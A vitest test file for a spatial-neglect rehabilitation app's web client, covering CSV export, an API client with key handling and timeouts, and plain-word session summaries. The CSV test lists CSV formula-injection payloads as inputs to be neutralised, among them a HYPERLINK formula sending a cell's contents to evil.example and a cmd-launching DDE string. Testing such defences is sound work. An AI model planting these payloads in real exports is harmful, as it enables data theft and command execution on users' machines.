import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { api, ApiError, clearKey, getKey, parseImport, setKey, takeFragment } from "@/lib/api";
import { CSV_HEADER, csvCell, toCsv } from "@/lib/csv";
import { afterHintWords, beforeHintWords, playedOn } from "@/lib/session";
import { fix, fmtWhen, pct, signed } from "@/lib/format";
import { cueWords, handWords, measures, soundCheckLine, startWords, therapistRows, toCard } from "@/lib/session";
import type { SessionJson } from "@/lib/types";
import demoJson from "../web/public/demo/sessions.json";

const demo = demoJson as unknown as SessionJson[];
const newestFirst = demo.slice().sort((a, b) => b.startedAt.localeCompare(a.startedAt));

describe("csv", () => {
  it("quotes everything and neutralises formulas, but keeps numbers", () => {
    expect(csvCell('say "hi"')).toBe('"say ""hi"""');
    expect(csvCell(null)).toBe('""');
    const link = '-1+HYPERLINK("http://evil.example/?"&B2,"Open the full report")';
    for (const evil of ['=HYPERLINK("x")', "+cmd", "-cmd|' /C calc'!A0", "@SUM(A1)", "\tx", "\rx", "\nx", link, "-2-3", "-1e5+A1", "-1.5=A1", " =1+1", "\u00a0-1+A1", "＝1+1"]) expect(csvCell(evil).startsWith("\"'"), evil).toBe(true);
    expect(toCsv([{ ...demo[0], summary: link }])).toContain('"\'-1+HYPERLINK(""http://evil.example/?""&B2,""Open the full report"")"');
    for (const n of [-0.21, 0, 12, -7, 1e-7, -1.5e21, 3.25]) expect(csvCell(n)).toBe(`"${n}"`);
    // A minus in the middle runs nothing: words, days and times stay as they are.
    for (const fine of ["2026-12-24", "Rested - well", "10:05", "a=b"]) expect(csvCell(fine)).toBe(`"${fine}"`);
  });
  it("has one header and one 42-column row per session, ending in CRLF", () => {
    const csv = toCsv(demo);
    const rows = csv.trimEnd().split("\r\n");
    expect(rows).toHaveLength(demo.length + 1);
    expect(rows[0].split(",")).toHaveLength(42);
    for (const r of rows.slice(1)) expect(r.match(/","/g)!.length + 1).toBe(42);
    expect(csv.endsWith("\r\n")).toBe(true);
  });
  it("says how many on the neglected side were found before the first hint, in two plain cells", () => {
    const s = structuredClone(demo[0]) as (typeof demo)[number];
    s.cues = { ...s.cues, hint1: 1, hint2: 0, firstHintS: 0.5 };
    // The first find after a hint is marked as one. Here that's the very first.
    s.near.events = s.near.events.map((e, i) => (i ? e : { ...e, cued: true }));
    const header = CSV_HEADER.indexOf("found_before_hint");
    const row = toCsv([s]).trimEnd().split("\r\n")[1].split(",");
    expect(row[header]).toBe('"0"');
    expect(row[header + 1]).toBe(`"${s.near.items.filter((i) => i.kind === "whole" && i.side === "L").length}"`);
    expect(beforeHintWords(s)).toMatch(/^0 of \d+ on the left \(first hint at 1 s\)$/);
    const old = { ...s, cues: { hint1: 2, hint2: 0, beamEnd: 1 } };
    expect(beforeHintWords(old)).toBeNull();
  });
  it("puts finds after a hint and centre tones in their own cells, empty for older sessions", () => {
    const s = structuredClone(demo[0]) as (typeof demo)[number];
    s.near = { ...s.near, cuedFinds: { left: 2, right: 0 } };
    s.cues = { ...s.cues, hint1: 3, centreTones: 1 };
    s.settings = { ...s.settings, alertTone: true };
    const h = CSV_HEADER.indexOf("cued_left");
    const row = toCsv([s]).trimEnd().split("\r\n")[1].split(",");
    expect([row[h], row[h + 1], row[h + 2]]).toEqual(['"2"', '"0"', '"1"']);
    expect(afterHintWords(s)).toBe(`Left 2 of ${s.near.leftHits} found · Right 0 of ${s.near.rightHits} found`);
    const old = structuredClone(demo[0]) as (typeof demo)[number];
    delete old.near.cuedFinds;
    expect(afterHintWords(old)).toBeNull();
    const oldRow = toCsv([old]).trimEnd().split("\r\n")[1].split(",");
    expect(oldRow[h]).toBe('""');
  });
});

describe("api client", () => {
  beforeEach(() => { clearKey(); history.replaceState(null, "", "/"); });
  afterEach(() => vi.unstubAllGlobals());

  it("parses raw JSON or a Logger line, and rejects anything else", () => {
    const s = { schema: "purna.session.v1", n: [1] };
    expect(parseImport(JSON.stringify(s))).toEqual(s);
    expect(parseImport("12:01 [Lens] PURNA_SESSION " + JSON.stringify(s))).toEqual(s);
    expect(parseImport("PURNA_SESSION {broken")).toBeNull();
    expect(parseImport("")).toBeNull();
  });

  it("stores the key and lifts it out of the URL fragment", () => {
    setKey("abc");
    expect(getKey()).toBe("abc");
    const key = "A".repeat(43);
    history.replaceState(null, "", "/join#k=" + key);
    expect(takeFragment("k")).toBe(key);
    expect(location.hash).toBe("");
    history.replaceState(null, "", "/#k=short");
    expect(takeFragment("k")).toBeNull();
  });

  it("sends JSON with the bearer key; turns errors into plain ApiErrors", async () => {
    const f = vi.fn(async () => new Response(JSON.stringify({ ok: true }), { status: 200 }));
    vi.stubGlobal("fetch", f);
    expect(await api("/me", { auth: "KEY", method: "POST", body: { a: 1 } })).toEqual({ ok: true });
    const [url, init] = f.mock.calls[0] as unknown as [string, RequestInit];
    expect(url).toBe("/api/v1/me");
    expect((init.headers as Record<string, string>).authorization).toBe("Bearer KEY");

    vi.stubGlobal("fetch", async () => new Response(JSON.stringify({ error: { code: "expired", message: "This link has expired." } }), { status: 410 }));
    const e: any = await api("/doctor").catch((x) => x);
    expect(e).toBeInstanceOf(ApiError);
    expect([e.status, e.code, e.message]).toEqual([410, "expired", "This link has expired."]);

    vi.stubGlobal("fetch", async () => { throw new TypeError("Failed to fetch"); });
    expect(((await api("/me").catch((x) => x)) as any).code).toBe("offline");
    vi.stubGlobal("fetch", async () => new Response(null, { status: 204 }));
    expect(await api("/me", { method: "DELETE" })).toBeNull();
  });

  it("a filter on the way that answers \"fine\" with a page of its own, or with nothing, has done nothing", async () => {
    for (const body of ["<!doctype html><title>Blocked</title>", "", "null", "7"]) {
      vi.stubGlobal("fetch", async () => new Response(body, { status: 200 }));
      expect(await api("/me", { method: "DELETE" }).catch((x) => [x.status, x.code]), body).toEqual([0, "offline"]);
    }
  });

  it("gives up on a question that isn't answered, and later on whatever it was sending: that may have arrived, so all of it can be sent again", async () => {
    vi.useFakeTimers();
    const asked: RequestInit[] = [];
    vi.stubGlobal("fetch", (_: string, o: RequestInit) => { asked.push(o); return new Promise((_ok, no) => o.signal?.addEventListener("abort", () => no(new DOMException("aborted", "AbortError")))); });
    const got = api("/me", { auth: "KEY" }).catch((x) => x.code);
    vi.advanceTimersByTime(19_900);
    expect(asked[0].signal!.aborted).toBe(false);
    vi.advanceTimersByTime(200);
    expect(await got).toBe("offline");
    const saving = api("/me/import", { method: "POST", body: {} }).catch((x) => x.code);
    vi.advanceTimersByTime(29_900);
    expect(asked[1].signal!.aborted).toBe(false);
    vi.advanceTimersByTime(200);
    expect(await saving).toBe("offline");
    const code = api("/pair", { method: "POST", body: {} }).catch((x) => x.code);
    vi.advanceTimersByTime(59_900);
    expect(asked[2].signal!.aborted).toBe(false);                    // it's used up the moment it arrives
    vi.advanceTimersByTime(200);
    expect(await code).toBe("offline");
    vi.useRealTimers();
  });
});

describe("session helpers", () => {
  const s = newestFirst.find((x) => x.near.leftHits < x.near.leftTotal)!;
  it("cards carry the summary and per-side shares", () => {
    const c = toCard(s);
    expect(c.summary).toBe(s.summary);
    expect(c.leftPct).toBeCloseTo(s.near.leftHits / s.near.leftTotal);
    expect(c.hints).toBe(s.cues.hint1 + s.cues.hint2);
  });
  it("gives the four report tiles in plain words, plus the extras a session has", () => {
    const plain = { ...s, comfort: undefined, bisection: undefined, rest: undefined, near: { ...s.near, possibleSlips: 0 } };
    expect(measures(plain).map((m) => m.label)).toEqual(["Left vs right", "Broken ones touched", "Search order", "Turned to look"]);
    const extra = { ...s, comfort: "tired" as const, rest: { pauses: 1, pausedS: 20 }, hand: { asked: 2, waitedS: 14.2 }, bisection: { lines: [], meanDevPct: 14.6 }, near: { ...s.near, possibleSlips: 2 } };
    expect(measures(extra).slice(4).map((m) => m.value)).toEqual([
      "Middles marked 15% to the right", "2 broken ones touched right after a neighbour", "1 pause, 20 s", "Twice. The round waited 14 s.", "Tired",
    ]);
    expect(measures(s)[0].value).toBe(`Left ${s.near.leftHits}/${s.near.leftTotal}, right ${s.near.rightHits}/${s.near.rightTotal}`);
  });
  it("lists every therapist number", () => {
    const rows = Object.fromEntries(therapistRows(s));
    expect(rows["Centre of Cancellation"]).toBe(fix(s.near.coc));
    expect(rows["Absolute CoC (either way)"]).toBe(fix(s.near.coc === null ? null : Math.abs(s.near.coc)));
    expect(rows["At the end"]).toBeUndefined();
    expect(Object.fromEntries(therapistRows({ ...s, settings: { ...s.settings, feedback: "simple" } }))["At the end"]).toBe("One plain line (no replay)");
    expect(rows["Session id"]).toBe(s.sessionId);
    expect(rows["Far board found"]).toBeUndefined();
  });
  it("knows where a round was played, and never calls a turned view a head turn", () => {
    const on = (lensVersion: string) => ({ ...s, lensVersion });
    expect(["0.1.0", "0.1.0-web", "0.1.0-webxr"].map((v) => playedOn(on(v)))).toEqual(["glasses", "browser", "headset"]);
    const screen = Object.fromEntries(therapistRows(on("0.1.0-web")));
    expect(screen["Played on"]).toBe("A screen, in the browser (the view was turned by hand)");
    expect(screen["View: max left / right"]).toMatch(/^\d+° \/ \d+°$/);
    expect(screen["Head: max left / right"]).toBeUndefined();
    const glasses = Object.fromEntries(therapistRows(on("0.1.0")));
    expect(glasses["Played on"]).toBe("Glasses");
    expect(glasses["Head: max left / right"]).toBeTruthy();
    const csv = toCsv([on("0.1.0-web"), on("0.1.0-webxr")]).split("\r\n");
    expect(csv[0].endsWith(',"played_on","check_table"')).toBe(true);
    expect(csv[1].endsWith(',"browser",""')).toBe(true);
    expect(csv[2].endsWith(',"headset",""')).toBe(true);
  });
  it("formats numbers and times plainly", () => {
    expect(pct(0.834)).toBe("83%");
    expect(fix(-0.013)).toBe("−0.01");
    expect([fix(-0.001), fix(-0.4, 0), fix(0), fix(null)]).toEqual(["0.00", "0", "0.00", "–"]);          // never "−0"
    expect([signed(0.42), signed(-0.42), signed(0.001), signed(6.4, 0), signed(undefined)]).toEqual(["+0.42", "−0.42", "0.00", "+6", "–"]);
    expect(fmtWhen(new Date().toISOString())).toMatch(/^Today, /);
  });
  it("says yesterday for yesterday, also on the day after the clocks change", () => {
    const zone = process.env.TZ;
    try {
      for (const [tz, now, played] of [["Europe/Madrid", "2027-03-29T07:00:00Z", "2027-03-28T16:00:00Z"], ["America/New_York", "2027-03-15T13:00:00Z", "2027-03-14T22:00:00Z"], ["America/New_York", "2026-11-02T14:00:00Z", "2026-11-01T23:00:00Z"], ["Asia/Kolkata", "2026-12-24T02:00:00Z", "2026-12-23T12:00:00Z"]]) {
        process.env.TZ = tz;
        vi.setSystemTime(new Date(now));
        expect(fmtWhen(played), `${tz}, ${played}`).toMatch(/^Yesterday, /);
        expect(fmtWhen(now), tz).toMatch(/^Today, /);
      }
    } finally { vi.useRealTimers(); if (zone === undefined) delete process.env.TZ; else process.env.TZ = zone; }
  });
});

describe("how the hint was given", () => {
  const base = newestFirst[0];
  it("says the cue mode and whether the wait was fixed or adapted", () => {
    expect(cueWords(base)).toBe("Bell and beam, fixed 6 s wait");
    const adapted = { ...base, settings: { ...base.settings, cueMode: "light" as const, adaptiveDelay: true }, cues: { ...base.cues, waits: [6, 4.5], delayEndS: 4.5 } };
    expect(cueWords(adapted)).toBe("Beam only, wait adapted 6 → 4.5 s");
    const rows = Object.fromEntries(therapistRows(adapted));
    expect(rows["Hint given by"]).toBe("Beam only");
    expect(rows["Wait before each hint"]).toBe("6 s, 4.5 s");
    expect(rows["Hint after"]).toContain("then adapted (ended at 4.5 s)");
  });
  it("reads an older session (no cue fields) as bell and beam, fixed", () => {
    const old = JSON.parse(JSON.stringify(base));
    delete old.settings.cueMode; delete old.settings.adaptiveDelay; delete old.cues.waits; delete old.cues.delayEndS; delete old.soundCheck;
    expect(cueWords(old)).toBe("Bell and beam, fixed 6 s wait");
    expect(soundCheckLine(old)).toBeNull();
  });
  it("puts the sound check in one line, including a bell heard on the wrong side", () => {
    expect(soundCheckLine(base)).toBe("Bell placed L 3/3, R 3/3 → bell and beam");
    const old = JSON.parse(JSON.stringify(base)) as SessionJson;
    delete old.settings.hand; delete old.near.hands;
    // The hand: counted by the glasses when they could tell, else what was said at setup, else not recorded.
    expect(handWords(old)).toBe("Not recorded");
    expect(handWords({ ...old, settings: { ...old.settings, hand: "L" } })).toBe("Left hand (as said at setup)");
    expect(handWords({ ...old, settings: { ...old.settings, hand: "either" } })).toBe("Either hand (not fixed at setup)");
    expect(handWords({ ...old, near: { ...old.near, hands: { left: 0, right: 14 } } })).toBe("Right hand (all 14 pinches, seen by the glasses)");
    expect(handWords({ ...old, settings: { ...old.settings, hand: "R" }, near: { ...old.near, hands: { left: 3, right: 11 } } })).toBe("Both: right 11, left 3 pinches (seen by the glasses)");
    expect(Object.fromEntries(therapistRows(old))["Hand used"]).toBe("Not recorded");
    const wrong = { ...base, soundCheck: { leftCorrect: 1, leftTotal: 3, rightCorrect: 3, rightTotal: 3, wrongSide: 2, missed: 0, suggested: "light" as const } };
    expect(soundCheckLine(wrong)).toBe("Bell placed L 1/3, R 3/3, 2 heard on the wrong side → beam only");
    expect(Object.fromEntries(therapistRows(wrong))["Sound check"]).toContain("beam only");
  });
});

describe("where the search started", () => {
  it("names the third of the table where the first diya was lit", () => {
    const base = newestFirst[0];
    const w = startWords(base)!;
    expect(w).toMatch(/^(Left|Middle|Right) third \(-?\d\.\d\d\)/);
    expect(Object.fromEntries(therapistRows(base))["Search started"]).toBe(w);
  });
  it("flags a start on the far side from the neglected one, and is absent when nothing was lit", () => {
    const base = newestFirst[0];
    const rightmost = base.near.items.filter((i) => i.kind === "whole").sort((a, b) => b.x - a.x)[0];
    const s = { ...base, near: { ...base.near, events: [{ t: 1, id: rightmost.id, r: "lit" as const, yaw: 0 }] } };
    expect(startWords(s)).toMatch(/^Right third .*away from the neglected side$/);
    const none = { ...base, near: { ...base.near, events: [] } };
    expect(startWords(none)).toBeNull();
    expect(Object.fromEntries(therapistRows(none))["Search started"]).toBeUndefined();
  });
});
